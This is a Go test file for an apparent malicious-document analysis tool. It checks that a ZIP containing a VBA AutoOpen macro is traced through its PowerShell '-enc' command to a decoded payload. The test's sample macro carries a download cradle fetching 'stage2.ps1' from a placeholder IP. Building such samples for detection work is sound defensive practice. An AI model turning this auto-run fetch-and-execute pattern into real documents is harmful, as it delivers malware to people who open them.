package maldoctrace

import (
	"context"
	"encoding/json"
	"strings"
	"testing"

	"github.com/debugactiveprocess/MaldocTrace/report"
)

func findLayer(l *report.Layer, pred func(*report.Layer) bool) *report.Layer {
	if pred(l) {
		return l
	}
	for _, c := range l.Children {
		if f := findLayer(c, pred); f != nil {
			return f
		}
	}
	return nil
}

// ZIP → VBA text member → launched PowerShell command → decoded
// -EncodedCommand: one tree, with the indicator on the payload's layer.
func TestExecutionChain(t *testing.T) {
	enc := encodedTest(`(New-Object Net.WebClient).DownloadString('http://192.0.2.10/stage2.ps1')`)
	vba := "Sub AutoOpen()\r\nDim s As String\r\ns = \"powershell -enc " + enc + "\"\r\nShell s\r\nEnd Sub\r\n"
	data := zipOf(t, map[string]string{"invoice/macro.txt": vba})
	r := AnalyzeFromBytes(context.Background(), data, "loader.zip", Options{})
	c := r.Chain
	if c == nil || c.ID != "1" || c.ReachedBy != "input" || c.SHA256 != r.File.SHA256 {
		t.Fatalf("root=%+v", c)
	}
	member := findLayer(c, func(l *report.Layer) bool { return l.ReachedBy == "archive_member" })
	if member == nil || member.Type != "VBA source" || member.Location != "invoice/macro.txt" || member.Report != "0" || member.Verdict == "" {
		t.Fatalf("member=%+v", member)
	}
	cmd := findLayer(member, func(l *report.Layer) bool { return l.ReachedBy == "command" })
	if cmd == nil || !strings.Contains(cmd.Location, "powershell -enc") || len(cmd.Children) == 0 {
		t.Fatalf("command=%+v", cmd)
	}
	p := cmd.Children[0]
	if p.ReachedBy != "decoded_payload" || p.Type != "PowerShell" || p.Ref == "" || !strings.HasPrefix(p.ID, cmd.ID+".") {
		t.Fatalf("payload=%+v", p)
	}
	if !strings.Contains(strings.Join(p.Indicators, " "), "http://192.0.2.10/stage2.ps1") {
		t.Fatalf("payload indicators=%v", p.Indicators)
	}
	if r.Children[0].Report.Chain != nil {
		t.Fatal("child reports must not carry their own chain")
	}
	b, _ := json.Marshal(r)
	if !strings.Contains(string(b), `"chain":{"id":"1"`) {
		t.Fatal("JSON chain missing")
	}
	text := report.RenderText(r)
	if !strings.Contains(text, "-- Execution chain") || !strings.Contains(text, "└─ [1.1] VBA source macro.txt ← archive_member invoice/macro.txt") {
		t.Fatalf("text:\n%s", text)
	}
}
